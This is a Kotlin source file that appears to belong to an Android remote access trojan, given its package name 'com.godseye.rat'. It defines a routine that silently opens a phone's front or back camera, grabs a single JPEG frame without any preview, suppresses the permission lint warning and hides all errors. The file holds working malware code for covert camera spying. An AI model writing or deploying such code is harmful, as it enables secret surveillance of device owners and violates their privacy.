package com.godseye.rat

import android.annotation.SuppressLint
import android.content.Context
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Handler
import android.os.HandlerThread
import java.io.ByteArrayOutputStream
import java.nio.ByteBuffer

object CamCapture {

    /**
     * Capture one JPEG frame from [cameraIndex] (0=back, 1=front).
     * Blocking – call from a background thread.
     * Returns JPEG bytes or null on failure.
     */
    @SuppressLint("MissingPermission")
    fun capture(ctx: Context, cameraIndex: Int = 0): ByteArray? {
        val cm = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val ids = cm.cameraIdList
        if (ids.isEmpty()) return null
        val id = ids.getOrNull(cameraIndex) ?: ids[0]

        val thread = HandlerThread("ge-cam").apply { start() }
        val handler = Handler(thread.looper)

        var result: ByteArray? = null
        val latch = java.util.concurrent.CountDownLatch(1)

        try {
            val reader = ImageReader.newInstance(1280, 720, ImageFormat.JPEG, 1)
            reader.setOnImageAvailableListener({ ir ->
                val img = ir.acquireLatestImage() ?: return@setOnImageAvailableListener
                try {
                    val buf: ByteBuffer = img.planes[0].buffer
                    val bytes = ByteArray(buf.remaining())
                    buf.get(bytes)
                    result = bytes
                } finally {
                    img.close()
                    latch.countDown()
                }
            }, handler)

            cm.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(cam: CameraDevice) {
                    try {
                        val surfaces = listOf(reader.surface)
                        cam.createCaptureSession(surfaces,
                            object : CameraCaptureSession.StateCallback() {
                                override fun onConfigured(session: CameraCaptureSession) {
                                    try {
                                        val req = cam.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE).apply {
                                            addTarget(reader.surface)
                                            set(CaptureRequest.CONTROL_AF_MODE,
                                                CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE)
                                            set(CaptureRequest.JPEG_QUALITY, 85)
                                        }.build()
                                        session.capture(req, object : CameraCaptureSession.CaptureCallback() {
                                            override fun onCaptureFailed(s: CameraCaptureSession,
                                                                         r: CaptureRequest,
                                                                         f: CaptureFailure) {
                                                latch.countDown()
                                            }
                                        }, handler)
                                    } catch (t: Throwable) { latch.countDown() }
                                }
                                override fun onConfigureFailed(session: CameraCaptureSession) {
                                    latch.countDown()
                                }
                            }, handler)
                    } catch (t: Throwable) { latch.countDown() }
                }
                override fun onDisconnected(cam: CameraDevice) { cam.close(); latch.countDown() }
                override fun onError(cam: CameraDevice, e: Int)  { cam.close(); latch.countDown() }
            }, handler)

            latch.await(12, java.util.concurrent.TimeUnit.SECONDS)
        } catch (_: Throwable) {
            latch.countDown()
        } finally {
            thread.quitSafely()
        }

        return result
    }
}
